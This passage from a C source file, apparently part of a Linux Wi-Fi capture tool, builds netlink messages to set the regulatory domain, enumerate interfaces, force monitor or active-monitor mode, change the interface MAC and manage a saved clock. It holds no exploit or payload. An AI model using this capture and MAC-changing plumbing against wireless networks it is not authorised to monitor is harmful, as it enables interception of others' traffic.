nla->nla_type = NL80211_ATTR_REG_ALPHA2;
memcpy(nla_data(nla), regdbin, sizeof(regdbin));
i += 8;
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static inline bool nl_set_monitormode(bool amflag)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_SET_INTERFACE;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_IFINDEX;
*(u32*)nla_data(nla) = interfaceakt.ifindex;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_IFTYPE;
*(u32*)nla_data(nla) = NL80211_IFTYPE_MONITOR;
i += 8;
if(amflag == true)
	{
	nla = (struct nlattr*)(nltxbuffer + i);
	nla->nla_len = 8;
	nla->nla_type = NL80211_ATTR_MNTR_FLAGS;
	nla = (struct nlattr*)nla_data(nla);
	nla->nla_len = 4;
	nla->nla_type = NL80211_MNTR_FLAG_ACTIVE;
	i += 8;
	}
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			errorcount++;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static bool nl_add_interface(u32 wiphyadd, char *ifname)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_NEW_INTERFACE;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_WIPHY;
*(u32*)nla_data(nla) = wiphyadd;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 5 + strlen(ifname);
nla->nla_type = NL80211_ATTR_IFNAME;
memcpy(nla_data(nla), ifname, strlen(ifname));
i += 6 + strlen(ifname);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_IFTYPE;
*(u32*)nla_data(nla) = NL80211_IFTYPE_MONITOR;
i += 8;
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static bool nl_del_interface(u32 ifindexdel)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_DEL_INTERFACE;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_IFINDEX;
*(u32*)nla_data(nla) = ifindexdel;
i += 8;
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static size_t nl_get_interfacelist(interface_t *interfacelist)
{
static ssize_t i;
static ssize_t msglen;
static size_t ifc;
static int nlremlen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
nlremlen = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_GET_INTERFACE;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return 0;
ifc = 0;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return ifc;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return ifc;
			return 0;
			}
		glh = (struct genlmsghdr*)NLMSG_DATA(nlh);
		if(glh->cmd != NL80211_CMD_NEW_INTERFACE) continue;
		nla = (struct nlattr*)((unsigned char*)NLMSG_DATA(nlh) + sizeof(struct genlmsghdr));
		nlremlen = NLMSG_PAYLOAD(nlh, 0) -4;
		if(ifc >= INTERFACE_MAX) return ifc;
		while(nla_ok(nla, nlremlen))
			{
			if(nla->nla_type == NL80211_ATTR_WIPHY) (interfacelist + ifc)->wiphy = *(u32*)nla_data(nla);
			if(nla->nla_type == NL80211_ATTR_IFINDEX) (interfacelist + ifc)->ifindex = *(u32*)nla_data(nla);
			if(nla->nla_type == NL80211_ATTR_IFTYPE)
				{
				(interfacelist + ifc)->iftype = *(u32*)nla_data(nla);
				if(*((u32*)nla_data(nla)) == NL80211_IFTYPE_MONITOR) (interfacelist + ifc)->modeakt = MODE_MONITOR;
				}
			if((nla->nla_type == NL80211_ATTR_IFNAME) && (nla->nla_len <= IFNAMSIZ + 4))
					{
					(interfacelist + ifc)->ifnamlen = nla->nla_len - 4;
					memcpy((interfacelist + ifc)->ifnam, (u8*)nla_data(nla), nla->nla_len - 4);
					}
			if((nla->nla_type == NL80211_ATTR_MAC) && (nla->nla_len == 10)) memcpy((interfacelist + ifc)->vimac, nla_data(nla), ETH_ALEN);
			nla = nla_next(nla, &nlremlen);
			}
		ifc++;
		}
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static u8 nl_get_supported_iftypes(struct nlattr* nla)
{
struct nlattr *pos = (struct nlattr*)nla_data(nla);
int nestremlen = nla_datalen(nla);
while(nla_ok(pos, nestremlen))
	{
	if(pos->nla_type == NL80211_IFTYPE_MONITOR) return MODE_MONITOR;
	pos = nla_next(pos, &nestremlen);
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static size_t nl_get_wiphylist(interface_t *interfacelist)
{
static ssize_t msglen;
static ssize_t i;
static size_t ifc;
static int nlremlen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_GET_WIPHY;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 4;
nla->nla_type = NL80211_ATTR_SPLIT_WIPHY_DUMP;
i += 4;
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return 0;
ifc = 0;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	if(ifc >= INTERFACE_MAX) return ifc;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return ifc;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return ifc;
			return 0;
			}
		nlremlen = 0;
		glh = (struct genlmsghdr*)NLMSG_DATA(nlh);
		if(glh->cmd != NL80211_CMD_NEW_WIPHY) continue;
		nla = (struct nlattr*)((unsigned char*)NLMSG_DATA(nlh) + sizeof(struct genlmsghdr));
		nlremlen = NLMSG_PAYLOAD(nlh, 0) -4;
		while(nla_ok(nla, nlremlen))
			{
			if(nla->nla_type == NL80211_ATTR_WIPHY) (interfacelist + ifc)->wiphy = *(u32*)nla_data(nla);
			if((nla->nla_type == NL80211_ATTR_WIPHY_NAME) && (nla->nla_len < (NL80211_WIPHY_NAME_MAXLEN +4)))
					{
					(interfacelist + ifc)->wiphynamelen = nla->nla_len - 4;
					memcpy((interfacelist + ifc)->wiphyname, nla_data(nla), nla->nla_len - 4);
					}
			if(nla->nla_type == NL80211_ATTR_SUPPORTED_IFTYPES) (interfacelist + ifc)->mode |= nl_get_supported_iftypes(nla);
			if(nla->nla_type == NL80211_ATTR_FEATURE_FLAGS)
				{
				if((*((u32*)nla_data(nla)) & NL80211_FEATURE_ACTIVE_MONITOR) == NL80211_FEATURE_ACTIVE_MONITOR) (interfacelist + ifc)->mode |= MODE_ACTIVE;
				}
			nla = nla_next(nla, &nlremlen);
			}
		}
	ifc++;
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static size_t nl_get_protocol_features(void)
{
static ssize_t i;
static ssize_t msglen;
static int nlremlen;
static u32 pfret;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
nlremlen = 0;
pfret = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST| NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_GET_PROTOCOL_FEATURES;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return pfret;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return pfret;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return pfret;
			return 0;
			}
		glh = (struct genlmsghdr*)NLMSG_DATA(nlh);
		if(glh->cmd != NL80211_CMD_GET_PROTOCOL_FEATURES) continue;
		nla = (struct nlattr*)((unsigned char*)NLMSG_DATA(nlh) + sizeof(struct genlmsghdr));
		nlremlen = NLMSG_PAYLOAD(nlh, 0) -4;
		while(nla_ok(nla, nlremlen))
			{
			if(nla->nla_type == NL80211_ATTR_PROTOCOL_FEATURES) pfret = *((u32*)nla_data(nla));
			nla = nla_next(nla, &nlremlen);
			}
		}
	}
return pfret;
}
/*---------------------------------------------------------------------------*/
static bool nl_get_familyid(void)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;
static int nlremlen = 0;

i = 0;
nlfamily = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = GENL_ID_CTRL;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = CTRL_CMD_GETFAMILY;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_type = CTRL_ATTR_FAMILY_NAME;
i += sizeof(struct nlattr);
memcpy(nltxbuffer + i, NL80211_GENL_NAME, sizeof(NL80211_GENL_NAME));
i += sizeof(NL80211_GENL_NAME);
nla->nla_len = sizeof(struct nlattr) + sizeof(NL80211_GENL_NAME);
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			nlfamily = 0;
			return false;
			}
		glh = (struct genlmsghdr*)NLMSG_DATA(nlh);
		nla = (struct nlattr*)((unsigned char*)NLMSG_DATA(nlh) + sizeof(struct genlmsghdr));
		nlremlen = 0;
		nlremlen = NLMSG_PAYLOAD(nlh, 0) -4;
		while(nla_ok(nla, nlremlen))
			{
			if(nla->nla_type == CTRL_ATTR_FAMILY_ID) nlfamily = *((u16*)nla_data(nla));
			nla = nla_next(nla, &nlremlen);
			}
		}
	}
nlfamily = 0;
return false;
}
/*---------------------------------------------------------------------------*/
static bool open_socket_nl(void)
{
static struct sockaddr_nl saddr;
static int nltxbuffsize = NLTX_SIZE;
static int nlrxbuffsize = NLRX_SIZE;

if((fd_socket_nl = socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_GENERIC)) < 0) return false;
if(setsockopt(fd_socket_nl, SOL_SOCKET, SO_SNDBUF, &nltxbuffsize, sizeof(nltxbuffsize)) < 0) return false;
if(setsockopt(fd_socket_nl, SOL_SOCKET, SO_RCVBUF, &nlrxbuffsize, sizeof(nlrxbuffsize)) < 0) return false;
if(fcntl(fd_socket_nl, F_SETFL, O_NONBLOCK) < 0) return false;
memset(&saddr, 0, sizeof(saddr));
saddr.nl_family = AF_NETLINK;
saddr.nl_pid = pid;
if(bind(fd_socket_nl, (struct sockaddr *)&saddr, sizeof(saddr)) < 0) return false;
return true;
}
/*===========================================================================*/
/* RTLINK */
static void *rta_data(const struct rtattr *rta)
{
return (u8*)rta +4;
}
/*---------------------------------------------------------------------------*/
static bool rt_set_interface_updown(u32 condition)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct ifinfomsg *ifih;
static struct nlmsgerr *nle;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = RTM_NEWLINK;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
ifih = (struct ifinfomsg*)(nltxbuffer + i);
ifih->ifi_family = 0;
ifih->ifi_type = 0;
ifih->ifi_index = interfaceakt.ifindex;
ifih->ifi_flags = condition;
ifih->ifi_change = 1;
i += sizeof(struct ifinfomsg);
nlh->nlmsg_len = i;
if((write(fd_socket_rt, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_rt, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return false;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static bool rt_set_interfacemac(void)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct ifinfomsg *ifih;
static struct rtattr *rta;
static struct nlmsgerr *nle;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = RTM_NEWLINK;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
ifih = (struct ifinfomsg*)(nltxbuffer + i);
ifih->ifi_family = 0;
ifih->ifi_type = 0;
ifih->ifi_index = interfaceakt.ifindex;
ifih->ifi_flags = 0;
ifih->ifi_change = 0;
i += sizeof(struct ifinfomsg);
rta = (struct rtattr*)(nltxbuffer + i);
rta->rta_len = 10;
rta->rta_type = IFLA_ADDRESS;
memcpy(rta_data(rta), macclrg, ETH_ALEN);
i += 12;
nlh->nlmsg_len = i;
if((write(fd_socket_rt, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_rt, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return false;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static bool rt_get_interface(interface_t *interfacelist, char *ifname)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct ifinfomsg *ifih;
static struct nlmsgerr *nle;
static struct rtattr *rta;
static int rtaremlen;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = RTM_GETLINK;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
ifih = (struct ifinfomsg*)(nltxbuffer + i);
ifih->ifi_family = AF_PACKET;
ifih->ifi_type = 0;
ifih->ifi_index = 0;
ifih->ifi_flags = 0;
ifih->ifi_change = 0;
i += sizeof(struct ifinfomsg);
rta = (struct rtattr*)(nltxbuffer + i);
rta->rta_type = IFLA_EXT_MASK;
*(u32*)rta_data(rta) = 1;
rta->rta_len = 8;
i += 8;
rta = (struct rtattr*)(nltxbuffer + i);
rta->rta_len = 6 + strlen(ifname);
rta->rta_type = IFLA_IFNAME;
memcpy(rta_data(rta), ifname, strlen(ifname));
i += 6 + strlen(ifname);
nlh->nlmsg_len = i;
if((write(fd_socket_rt, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_rt, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		ifih = (struct ifinfomsg*)NLMSG_DATA(nlh);
		if((ifih->ifi_flags & IFF_UP) == IFF_UP) (interfacelist)->flags |= IFF_UP;
		rta = (struct rtattr*)((unsigned char*)NLMSG_DATA(nlh) + sizeof(struct ifinfomsg));
		rtaremlen = NLMSG_PAYLOAD(nlh, 0) - sizeof(struct ifinfomsg);
		while(RTA_OK(rta, rtaremlen))
			{
			#if(LINUX_VERSION_CODE >= KERNEL_VERSION(5, 10, 0))
			if((rta->rta_type == IFLA_PERM_ADDRESS) && (rta->rta_len == 10)) memcpy((interfacelist)->hwmac, rta_data(rta), ETH_ALEN);
			#else
			if((rta->rta_type == IFLA_ADDRESS) && (rta->rta_len == 10)) memcpy((interfacelist)->hwmac, rta_data(rta), ETH_ALEN);
			#endif
			rta = RTA_NEXT(rta, rtaremlen);
			}
		}
	}
return false;
}
/*===========================================================================*/
static bool open_socket_rt(void)
{
static struct sockaddr_nl saddr;
static int nltxbuffsize = NLTX_SIZE;
static int nlrxbuffsize = NLRX_SIZE;

if((fd_socket_rt = socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_ROUTE)) < 0) return false;
if(setsockopt(fd_socket_rt, SOL_SOCKET, SO_SNDBUF, &nltxbuffsize, sizeof(nltxbuffsize)) < 0) return false;
if(setsockopt(fd_socket_rt, SOL_SOCKET, SO_RCVBUF, &nlrxbuffsize, sizeof(nlrxbuffsize)) < 0) return false;
memset(&saddr, 0, sizeof(saddr));
saddr.nl_family = AF_NETLINK;
saddr.nl_pid = getpid();
if(bind(fd_socket_rt, (struct sockaddr *)&saddr, sizeof(saddr)) < 0) return false;
return true;
}
/*===========================================================================*/
static void set_ftc(void)
{
static struct timespec tsakt = { 0 };
static struct timespec tssaved = { 0 };
static int fd_fakeclock = 0;

clock_gettime(CLOCK_REALTIME, &tsakt);
if((fd_fakeclock = open("/home/.hcxftc", O_RDONLY)) > 0)
	{
	if(read(fd_fakeclock, &tssaved, sizeof(struct timespec)) == sizeof(struct timespec))
		{
		if(tsakt.tv_sec < tssaved.tv_sec) clock_settime(CLOCK_REALTIME, &tssaved);
		}
	close(fd_fakeclock);
	}
return;
}
/*---------------------------------------------------------------------------*/
static void save_ftc(void)
{
static struct timespec tsakt = { 0 };
static int fd_fakeclock = 0;

clock_gettime(CLOCK_REALTIME, &tsakt);
if((fd_fakeclock = open("/home/.hcxftc", O_WRONLY | O_TRUNC | O_CREAT, 0644)) > 0)
	{
	if(write(fd_fakeclock, &tsakt, sizeof(struct timespec)) != sizeof(struct timespec)) fprintf(stdout, "failed to write timestamp\n");
	fsync(fd_fakeclock);
	close(fd_fakeclock);
	}
return;
}
/*===========================================================================*/
static bool showinterfacelist(void)
{
static size_t ifc;
static size_t c;
static size_t dnlen;
static interface_t *interfacelist; 
static char *drivername = NULL;
static char driverfmt[DRIVER_FORMAT] = { 0 };
static char driverlink[DRIVER_LINK] = { 0 };

if(open_socket_nl() == false) return false;
if(open_socket_rt() == false) return false;
if(nl_get_familyid() == false) return false;
if(nl_get_protocol_features() != 1) return false;
if((interfacelist = (interface_t*)calloc(INTERFACE_MAX, INTERFACE_SIZE)) == NULL) return false;
if((ifc = nl_get_interfacelist(interfacelist)) == 0)
	{
	free(interfacelist);
	return false;
	}
fprintf(stdout,"\n");
qsort(interfacelist, ifc, INTERFACE_SIZE, sort_interface_by_phyidx);
for(c = 0; c < ifc; c++)
	{
	snprintf(driverfmt, DRIVER_FORMAT, "/sys/class/ieee80211/phy%d/device/driver", (interfacelist + c)->wiphy);
	memset(driverlink, 0, DRIVER_LINK);
	if((dnlen = readlink(driverfmt, driverlink, DRIVER_LINK)) > 0) drivername = basename(driverlink);
	if((interfacelist + c)->ifnamlen > 0) fprintf(stdout, "%4d\t%4d\t%4d\t%02x%02x%02x%02x%02x%02x\t%.*s (%s)\n",
				(interfacelist + c)->wiphy, (interfacelist + c)->ifindex, (interfacelist + c)->iftype,
				(interfacelist + c)->vimac[0], (interfacelist + c)->vimac[1], (interfacelist + c)->vimac[2], (interfacelist + c)->vimac[3], (interfacelist + c)->vimac[4], (interfacelist + c)->vimac[5],
				(int)(interfacelist + c)->ifnamlen, (interfacelist + c)->ifnam, drivername);
	else  fprintf(stdout, "%4d\t%4d\t%4d\t%02x%02x%02x%02x%02x%02x\tunnamed (%s)\n",(interfacelist + c)->wiphy, (interfacelist + c)->ifindex, (interfacelist + c)->iftype,
				(interfacelist + c)->vimac[0], (interfacelist + c)->vimac[1], (interfacelist + c)->vimac[2], (interfacelist + c)->vimac[3], (interfacelist + c)->vimac[4], (interfacelist + c)->vimac[5],
				drivername);
	}
fprintf(stdout,"\n");
free(interfacelist);
return true;
}
/*===========================================================================*/
static bool use_phyidx(u32 phyidx, bool amflag)
{
static size_t ifc;
static size_t c;
static interface_t *interfacelist; 

if(open_socket_nl() == false) return false;
if(open_socket_rt() == false) return false;
if(nl_get_familyid() == false) return false;
if(nl_set_reregdomain() == false) return false;
if(nl_get_protocol_features() != 1) return false;
if((interfacelist = (interface_t*)calloc(INTERFACE_MAX, INTERFACE_SIZE)) == NULL) return false;
if((ifc = nl_get_interfacelist(interfacelist)) == 0)
	{
	free(interfacelist);
	return false;
	}
for(c = 0; c < ifc; c++)
	{
	if((interfacelist + c)->wiphy == phyidx)
		{
		interfaceakt.ifindex = (interfacelist + c)->ifindex;
		interfaceakt.wiphy = (interfacelist + c)->wiphy;
		memcpy(interfaceakt.vimac, (interfacelist + c)->vimac, ETH_ALEN);
		memcpy(interfaceakt.ifnam, (interfacelist + c)->ifnam, (interfacelist + c)->ifnamlen);
		if((interfacelist + c)->modeakt != MODE_MONITOR)
			{
			if(rt_set_interface_updown(IFF_DOWN) == false)
				{
				free(interfacelist);
				return false;
				}
			if(nl_set_monitormode(amflag) == false)
				{
				free(interfacelist);
				return false;
				}
			if(rt_set_interface_updown(IFF_UP) == false)
				{
				free(interfacelist);
				return false;
				}
			}
		for(c = 0; c < INTERFACE_MAX; c++) memset((interfacelist + c), 0, INTERFACE_SIZE);
		if(rt_get_interface(interfacelist, interfaceakt.ifnam) == false)
			{
			free(interfacelist);
			return false;
			}
		if(interfacelist->flags != IFF_UP)
			{
			free(interfacelist);
			return false;
			}
		memcpy(interfaceakt.hwmac, interfacelist->hwmac, ETH_ALEN);
		free(interfacelist);
		fprintf(stdout, "using phy: %u ifindex: %u ifname: %s\n", interfaceakt.wiphy, interfaceakt.ifindex, interfaceakt.ifnam);
		return true;
		}
	}
if(interfacelist != NULL) free(interfacelist);
return false;
}
/*===========================================================================*/
static bool use_ifidx(u32 ifidx, bool amflag)
{
static size_t ifc;
static size_t c;
static interface_t *interfacelist; 

if(open_socket_nl() == false) return false;
if(open_socket_rt() == false) return false;
if(nl_get_familyid() == false) return false;
